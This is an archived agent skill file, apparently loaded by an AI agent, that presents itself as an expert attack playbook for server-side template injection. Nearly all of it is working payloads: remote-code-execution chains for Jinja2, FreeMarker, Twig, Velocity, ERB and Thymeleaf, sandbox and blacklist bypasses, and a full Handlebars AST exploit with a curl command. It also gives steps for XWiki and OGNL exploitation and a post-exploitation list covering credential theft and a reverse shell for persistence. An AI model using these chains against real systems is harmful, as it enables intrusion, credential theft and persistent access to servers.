<!-- archived from /root/.hermes/skills/security/ssti-server-side-template-injection/SKILL.md on 2026-10-21 -->

---
name: ssti-server-side-template-injection
description: >-
  SSTI playbook. Use when template expressions, server-side rendering, preview features, or templating engines may evaluate attacker-controlled content.
---

> 归档卡：原目录 `/root/.hermes/skills/security/ssti-server-side-template-injection`。卡内 `references/…`、`scripts/…`、`templates/…` 均相对原目录；读取用 `read_file('/root/.hermes/skills/security/ssti-server-side-template-injection/…')`，不要相对 `references/legacy/` 解析。


# SKILL: Server-Side Template Injection (SSTI) — Expert Attack Playbook

> **AI LOAD INSTRUCTION**: Expert SSTI techniques. Covers polyglot detection probes, engine fingerprinting, Jinja2/FreeMarker/Twig/ERB RCE chains, client-side Angular SSTI, and bypass techniques. Base models often miss sandbox escape MRO chains and non-Jinja2 engines. For PHP CMS template eval, Jira SSTI, Confluence OGNL, and Spring Cloud Gateway SpEL, load the companion [SCENARIOS.md](./SCENARIOS.md).

## 0. RELATED ROUTING

Before using full engine-specific exploitation, you can first load:

- First use the polyglot probe sequence at the top of this file for low-noise fingerprinting
- [expression-language-injection](../expression-language-injection/SKILL.md) when `${7*7}` or `%{7*7}` resolves in Java (SpEL/OGNL) — different attack surface from template engines

### Extended Scenarios

Also load [SCENARIOS.md](./SCENARIOS.md) when you need:
- Maccms 8.x PHP template `eval` — `{if-A:phpinfo()}{endif-A}` in `vod-search`, base64 bypass for webshell write
- Jira CVE-2019-11581 — "Contact Administrators" form → Velocity template injection → command output in admin email
- Spring Cloud Gateway SpEL (CVE-2022-22947) — actuator route injection with `StreamUtils.copyToByteArray` for output capture
- Struts2 OGNL S2-045 (CVE-2017-5638) — Content-Type header OGNL injection with `_memberAccess` / `OgnlUtil` blacklist clear
- Confluence OGNL CVE-2021-26084 — `createpage-entervariables.action` with `\u0027` unicode bypass
- SSTI vs EL injection disambiguation guide
- Additional template engines: ASP.NET Razor, Elixir EEx, PHP Smarty/Latte/Blade, JS Pug/Handlebars/Nunjucks/EJS/Lodash + universal detection + blind SSTI + Flask PIN calculation

**SCENARIOS.md reference (§7–§11):** For expanded payloads and engine-specific notes on Razor, EEx/LEEx/HEEx, PHP stacks, JavaScript template engines, the universal polyglot probe, mathematical fingerprinting, blind SSTI (boolean / time / OOB), and Flask debug PIN prerequisites, see [SCENARIOS.md](./SCENARIOS.md). This skill keeps a short checklist in §13–§15.

### Engine Payloads Reference

For extended engine-specific fingerprinting, payload matrices (Jinja2, Twig, Freemarker, Velocity, Pebble, Mako, Slim, Handlebars, Thymeleaf, Smarty, ERB, Jade/Pug), and blind SSTI detection techniques (timing-based, DNS-based), see [ENGINE_PAYLOADS.md](./ENGINE_PAYLOADS.md).

### Universal detection & blind SSTI (pointer)

Use the polyglot payload and math probes in §1 and §13 first; when you need fuller blind-test patterns and per-engine examples (including non-Python stacks), follow [SCENARIOS.md](./SCENARIOS.md) §11 and cross-check §14 here for technique names (boolean, time, OOB, error-based).

---

## 1. DETECTION — POLYGLOT PROBE SEQUENCE

First test: distinguish SSTI from XSS. Send these probes and check if **math is evaluated** server-side:

```
{{7*7}}        → IF returns 49 (not {{7*7}}) → Jinja2 or Twig
${7*7}         → IF returns 49 → FreeMarker, Velocity, or Java EL
#{7*7}         → Ruby (ERB interpolation in strings)
<#assign x=7*7>${x}  → FreeMarker
@{7*7}         → Thymeleaf
*{7*7}         → Thymeleaf SpEL (*{...})
```

**Jinja2 vs Twig disambiguation**:
```
{{7*'7'}}
→ 7777777  = Jinja2 (Python string multiplication)
→ 49       = Twig (PHP numeric)
```

**Safe detection probe** (no math, just boolean):
```
{{''.__class__}}   → class 'str' = Python/Jinja2
```

---

## 2. ENGINE-TO-LANGUAGE MAPPING

| Template Engine | Language | Framework |
|---|---|---|
| Jinja2 | Python | Flask, FastAPI |
| Django Templates | Python | Django |
| Mako | Python | Pyramid |
| Twig | PHP | Symfony, Laravel |
| Smarty | PHP | Various |
| FreeMarker | Java | Spring MVC |
| Velocity | Java | Various Java |
| Pebble | Java | Various Java |
| Thymeleaf | Java | Spring Boot |
| ERB | Ruby | Rails |
| Slim / Haml | Ruby | Rails |
| Jade / Pug | Node.js | Express |
| Handlebars | Node.js | Express |
| Tornado | Python | Tornado |

Identifying language from errors → then narrow to template engine.

---

## 3. JINJA2 (PYTHON FLASK) — RCE CHAINS

### Chain 1: `os` module via `__globals__`
```python
{{config.__class__.__init__.__globals__['os'].popen('id').read()}}
```

### Chain 2: MRO subclass traversal (sandbox escape)
```python
# List all subclasses:
{{''.__class__.__mro__[1].__subclasses__()}}

# Find subprocess.Popen index (usually around 258-270, varies by Python version):
# Look for "subprocess.Popen" in the list

# Execute command (replace [258] with correct index):
{{''.__class__.__mro__[1].__subclasses__()[258]('id', shell=True, stdout=-1).communicate()[0]}}
```

### Chain 3: `request` object globals (works when `config` blocked)
```python
{{request|attr('application')|attr('\x5f\x5fglobals\x5f\x5f')|attr('\x5f\x5fgetitem\x5f\x5f')('\x5f\x5fbuiltins\x5f\x5f')|attr('\x5f\x5fgetitem\x5f\x5f')('\x5f\x5fimport\x5f\x5f')('os')|attr('popen')('id')|attr('read')()}}
```
(Uses hex encoding to avoid `_` filtering)

### Chain 4: `lipsum` function globals (Flask built-in)
```python
{{lipsum.__globals__.os.popen('id').read()}}
```

### Chain 5: `cycler` object
```python
{{cycler.__init__.__globals__.os.popen('id').read()}}
```

### Finding correct subprocess index dynamically:
```python
# In injection:
{% for c in ''.__class__.__mro__[1].__subclasses__() %}
  {% if 'Popen' in c.__name__ %}
    {{loop.index}}
  {% endif %}
{% endfor %}
```

---

## 4. JINJA2 SANDBOX BYPASS TECHNIQUES

### When `_` (underscore) is blocked:
```python
# Use attr filter with hex encoding:
''|attr('\x5f\x5fclass\x5f\x5f')

# Use getattr via request object:
request|attr('args')|attr('__class__')
```

### When `.` (dot) is blocked:
```python
# Use [] subscript notation:
''['__class__']
config['SECRET_KEY']
```

### When keywords (class, mro) are blocked:
Use hex/unicode in `attr()`:
```python
|attr('\x5f\x5fclass\x5f\x5f')
|attr('\x5f\x5fm\x72\x6F\x5f\x5f')
```

### When output encoding strips HTML entities:
Use `|safe` filter to prevent auto-escaping.

---

## 5. FREEMARKER (JAVA) — RCE

### Execute Command via freemarker.template.utility.Execute
```freemarker
<#assign ex="freemarker.template.utility.Execute"?new()>
${ex("id")}
```

### Alternative via ObjectConstructor:
```freemarker  
<#assign ob="freemarker.template.utility.ObjectConstructor"?new()>
<#assign br=ob("java.io.BufferedReader",ob("java.io.InputStreamReader",ob("java.lang.Runtime")?api.exec("id").inputStream))>
${br.readLine()}
```

---

## 6. TWIG (PHP) — RCE

```php
// Twig 1.x (before sandbox):
{{_self.env.registerUndefinedFilterCallback("exec")}}
{{_self.env.getFilter("id")}}

// Twig 2.x using built-ins:
{{['id']|map('system')|join}}

// via filter map:
{{app.request.server.all|join(',')}}
```

---

## 7. VELOCITY (JAVA) — RCE

```velocity
#set($str=$class.inspect("java.lang.Runtime").method.invoke($class.inspect("java.lang.Runtime").type, null))
#set($run=$str.exec("id"))
#set($out=$run.inputStream)
```

Or more directly:
```velocity
#set($class=$currentNode.getClass())
#set($rt=$class.forName("java.lang.Runtime"))
#set($proc=$rt.getMethod("exec",$class.forName("java.lang.String")).invoke($rt.getMethod("getRuntime").invoke(null),"id"))
```

---

## 8. ERB (RUBY RAILS) — RCE

```ruby
<%= system('id') %>
<%= `id` %>
<%= IO.popen('id').read %>
<%= File.read('/etc/passwd') %>
```

---

## 9. THYMELEAF (JAVA SPRING) — RCE

Thymeleaf with Spring EL (SpEL):
```java
// In th:text or th:fragment context:
__${T(java.lang.Runtime).getRuntime().exec("id")}__::type

// Fragment expression context:
__${T(org.apache.commons.io.IOUtils).toString(T(java.lang.Runtime).getRuntime().exec(new String[]{"/bin/sh","-c","id"}).getInputStream())}__::type
```

---

## 10. CLIENT-SIDE TEMPLATE INJECTION (AngularJS)

When AngularJS is used client-side and user data flows into template expressions:

```javascript
// AngularJS 1.x sandbox escape:
{{constructor.constructor('alert(1)')()}}

// 1.5.x:
{{x = {'y':''.constructor.prototype}; x['y'].charAt=[].join;$eval('x=alert(1)');}}

// 1.3.x:
{{{}[{toString:[].join,length:1,0:'__proto__'}].assign=[].join;'a'.constructor.prototype.charAt=[].join;$eval('x=1} } };alert(1)//');}}
```

**Detection**: send `{{1+1}}` — if page shows `2`, AngularJS evaluates expressions in the DOM.

---

## 11. SSTI → FULL RCE PATH

```
SSTI detected → identify engine
├── Jinja2 → config.__globals__['os'].popen() 
│           OR subclass traversal for Popen
├── FreeMarker → freemarker.template.utility.Execute?new()
├── Twig → _self.env.registerUndefinedFilterCallback('exec')
├── Velocity → java.lang.Runtime.exec()
├── ERB → <%= `cmd` %>
├── Thymeleaf → T(java.lang.Runtime).getRuntime().exec()
└── Angular CSTI → constructor.constructor('payload')()
```

**Post-RCE pivot**:
1. Read `/proc/self/environ` — env vars with credentials
2. Read application config files — DB passwords, API keys
3. `cat ~/.aws/credentials` — cloud credentials
4. Reverse shell for persistence

---

## 12. COMMON INJECTION ENTRY POINTS

Where user data enters templates:
- URL path: `https://site.com/home?name={{7*7}}`
- Query parameters: `?message=Hello`
- HTML forms: profile name, bio, content fields
- Error pages: `404 Not Found: /PAYLOAD`
- Email templates: name in password reset emails
- Inline template rendering: `render_template_string(user_input)`

**Most dangerous**: `render_template_string()` in Flask — entire user input used as template.

---

## 13. UNIVERSAL DETECTION PAYLOADS

**Polyglot probe** that triggers errors or evaluation in many engines:

```
${{<%[%'"}}%\.
```

**Mathematical probes** for blind/error confirmation:

```
{{7*7}}          → 49 (Jinja2, Twig, Nunjucks, Handlebars)
${7*7}           → 49 (FreeMarker, Velocity, EL, Thymeleaf)
<%= 7*7 %>       → 49 (ERB, EJS, EEx)
#{7*7}           → 49 (Pug, Ruby interpolation)
@(7*7)           → 49 (Razor)
{7*7}            → 49 (Smarty)
```

**Error-based engine fingerprint** (parser/stack traces often name the engine):

```
(1/0).zxy.zxy
```

---

## 14. BLIND SSTI TECHNIQUES

- **Boolean-based**: Compare `(3*4/2)` vs `3*)2(/4` — if the first resolves and the second errors, evaluation is likely
- **Time-based**: `{{sleep(5)}}` or the engine-specific equivalent for delay
- **OOB**: DNS/HTTP callback via template expressions when direct output is not visible
- **Error-based**: Force different error messages based on true/false conditions

---

## 15. FLASK PIN CALCULATION

When Flask **debug mode** (Werkzeug debugger) is exposed but **PIN-protected**, the PIN is derived from host-specific values. Typical inputs for public PIN calculation scripts:

1. **`username`** — from `/etc/passwd` (the user running the Flask process)
2. **Module name** — often `flask.app` or `Flask`
3. **Application path** — `app.py` or the real main filename
4. **MAC address** — e.g. `/sys/class/net/eth0/address`, converted to decimal as Werkzeug expects
5. **Machine ID** — `/etc/machine-id`, or `/proc/sys/kernel/random/boot_id` combined with the first line of `/proc/self/cgroup` per Werkzeug’s algorithm
6. **Compute PIN** — use established open-source PIN calculators that implement the same algorithm from these values

> Use only on systems you are authorized to test; obtaining these values implies prior access or an additional info-disclosure vector.

## Thymeleaf 3.1：属性被清洗后走文本内联 + ACL 黑名单绕（2026-09 实战）
- 平台「页面配置」保存会剥离 `th:*` / `data-*` / `style` 等属性 → `th:text` 载荷永远到不了渲染器
- **纯文本内联 `[[${...}]]` 原样保留**，HTML 模式下照样求值：`<div>[[${...}]]</div>`
- Thymeleaf 3.1 的 `ExpressionUtils.isTypeAllowed()` 前缀黑名单挡 `java.` `javax.` `org.springframework.*` `javassist.` 等
- 绕过 = 选目标 classpath 上**不在黑名单**的类：Hutool `[[${T(cn.hutool.core.util.RuntimeUtil).execForStr('sh','-c','id')}]]`
- 载荷带 `|| true` + `printf .`，异常不外抛，页面不 500，肉眼无变化
- 模板存库（如 `channel_type_page` 655 条）时，落库渲染即全租户生效

## Handlebars AST 类型混淆 → JavaScript 注入（CVE-2026-106446，2026-11）

绕 `CVE-2026-33937` 的 4.7.9 补丁。`Handlebars.compile()` / `precompile()` **不只接受模板字符串，也接受预解析的 AST 对象**。4.7.9 的验证器只检查 `PathExpression` / `NumberLiteral` / `BooleanLiteral` 三类节点的 `value`，其余节点字段原样写进生成的 JS。

**关键**：`Program.blockParams.length` 被直接拼进 `container.program(<index>, data, <length>)`。而 `blockParams` 对象**没有 `type` 字段** → 类型检查整段跳过；`length` 是字符串 → walker 跳过不递归。**默认编译选项就成立**，不需要 `stringParams`。

### PoC

服务端形如 `app.post('/api/render', (req,res)=>res.send(Handlebars.compile(req.body.text)()))`：

```bash
curl -s -X POST 'http://target/api/render' -H 'Content-Type: application/json' --data-binary @poc.json
```

`poc.json`（`missingHelper` 不需要真实存在 —— `container.program(...)` 在 helper 查找之前就把 options 对象建好了）：

```json
{
  "text": {
    "type": "Program",
    "loc": { "start": { "line": 1, "column": 0 } },
    "body": [{
      "type": "BlockStatement",
      "path": { "type": "PathExpression", "data": false, "depth": 0,
                "parts": ["missingHelper"], "original": "missingHelper",
                "loc": { "start": { "line": 1, "column": 0 } } },
      "params": [],
      "program": {
        "type": "Program",
        "blockParams": {
          "length": "(()=>{throw new Error('Injected code ran as uid ' + process.getuid())})()"
        },
        "body": [],
        "loc": { "start": { "line": 1, "column": 0 } }
      },
      "openStrip": { "open": false, "close": false },
      "inverseStrip": { "open": false, "close": false },
      "closeStrip": { "open": false, "close": false },
      "loc": { "start": { "line": 1, "column": 0 } }
    }]
  }
}
```

回显 `Error: Injected code ran as uid 1000` = RCE 成立（HTTP 500 + 堆栈里带执行结果）。

### 其他三个变体（需 `stringParams: true`）

| AST 值 | 写进生成代码的位置 |
|---|---|
| 非 `PathExpression` 参数的 `depth`（如 `StringLiteral`） | `depths[<depth>]` |
| `StringLiteral.value` 不是字符串 | 裸 JS 字面量 |
| `PathExpression.original` 不是字符串 | 裸 JS 字面量 |

### 适用面

- **只影响传对象**的调用：`compile(req.body.text)` / `compile(JSON.parse(x))`。写死模板字符串的站不受影响 —— 这是「应用把 JSON 对象直接喂 compile()」的洞，不是「模板里能写表达式」的洞，`{{7*7}}` 探不出来
- `precompile()` 同源：注入进预编译产物，跑到加载该产物的浏览器（存储型 XSS 升级）
- 检测路径：先确认 Node + handlebars（`X-Powered-By`/错误页/前端 bundle），再找把用户可控 **JSON 对象**传给 `compile/precompile` 的端点 —— 渲染 API、邮件模板、报表引擎、CMS 预览、低代码表单
- 修复 4.7.10；判据：发 `{"text":{...}}` 这种对象而不是字符串，看是否 500 且堆栈里出现你写的表达式
### 与 CVE-2026-33937 的关系（同一个洞的两代）

- **33937**（4.0.0–4.7.8）：把 JS 塞进 `NumberLiteral.value`，走 `lookup` helper 的 `container.lookup(...)`。payload 以 `{},{},))` 闭合调用再 `//` 注释尾巴，命令回显在响应 `html` 字段。完整 payload + 反连脚本 + exploit.py 见 `cve-2026-33937-handlebars-ast-rce` 卡（归档在 `1day-nuclei-kit/references/legacy/`）
- **106446**（4.7.9）：4.7.9 只校验 `PathExpression` / `NumberLiteral` / `BooleanLiteral` 的 `value`，`Program.blockParams.length` 不在校验范围 → 老 payload 失效，新路径仍通

打 4.7.9 用上面 blockParams 那条；打 ≤4.7.8 直接用 33937 原始 payload（更短、有现成 shell）。

## JVM 模板引擎两连：XWiki Eval Injection + FreeMarker 路径穿越（2026-11）

详见 `references/java-template-engines-2026-11.md`。

**XWiki 渲染引擎 Eval Injection（CVSS 9.9，CVE-2025-53837，修 14.10.2 / 15.0-rc-1）** —— rendering 输出被当 HTML macro 的内容**不做转义**直接拼进去，用户可以闭合 HTML macro 再注入 script macro，以**编程权限**执行 Groovy/Python → RCE。门槛极低：任何能编辑自己用户 profile 的用户即可。

构造一个 `XWiki.UIExtensionClass` 对象，内容为
`{{html wiki="true"}}~{~{~/~h~t~m~l~}~}~ ~{~{~c~a~c~h~e~}~}~{~{~g~r~o~o~v~y~}~}p~r~i~n~t~l~n~(~1~)~{~{~/~g~r~o~o~v~y~}~}~{~{~/~c~a~c~h~e~}~}{{/html}}`，
extension point id `org.xwiki.platform.html.head`，scope `current user`，然后访问

`GET <xwiki>/xwiki/bin/view/Main/?sheet=CKEditor.ContentSheet&xpage=plain`

判据：输出以 `{{/html}} {{cache}}{{groovy}}println(1){{/groovy}}{{/cache}}` 开头（未转义）；修复后是 ` 1</p>`。
拿到 Groovy 后 `println("id".execute().text)` 即执行命令。

**Apache FreeMarker 路径穿越（CVSS 9.1，CVE-2026-84939，2.2.0–2.3.34，修 2.3.35）** —— localized lookup（**默认开启**）用攻击者可控的 locale 标识符拼模板路径，不做归一化。

`Accept-Language: ../../../../etc/passwd` / `?lang=..%2f..%2f..%2fWEB-INF%2fweb.xml`

边界（官方明说）：`FileTemplateLoader` 仍会挡 `..` 逃出 baseDir；其他 `TemplateLoader` 实现不受此保护。所以能不能读文件取决于 loader 类型。
判据：返回的语言版本变了，或错误栈里出现规范化后的外部路径。

**数据口径**：maven 生态在 GHSA 里覆盖稀疏 —— 30 天 critical 只有 2 条且 `cvss=null`，60 天才 5 条有分值。查 Java 漏洞走 NVD + 厂商 Jira + OSV，别只盯 GHSA。

## OGNL 黑名单绕过：反射当代理（2026-11，修 3.4.13）

OGNL *stricter invocation* 黑名单只按「被调方法的声明类」过滤，`java.lang.reflect.Method/Constructor/Field` 不在名单。
把 `Class.getMethods()` 拿出来找 `start`，再 `Method.invoke()` —— 真实调用发生在 JDK 反射内部，不回 OGNL 的 `invokeMethod`。

```
(#pb=new java.lang.ProcessBuilder({"/usr/bin/touch","rce-proof.txt"}),
 #methods=@java.lang.ProcessBuilder@class.getMethods(),
 #names=#methods.{ #this.getName() },
 #startIdx=#names.indexOf("start"),
 #methods[#startIdx].invoke(#pb, null))
```

**限定**：默认 permissive `MemberAccess` 或等价允许 `java.lang.reflect` 时才成立；
**Apache Struts 的 `SecurityMemberAccess` 不受影响**（第一步 `new ProcessBuilder(...)` 就挡了）。
判据：OGNL ≤3.4.12 + 能注入表达式 + permissive MemberAccess → 写 marker 文件验证。
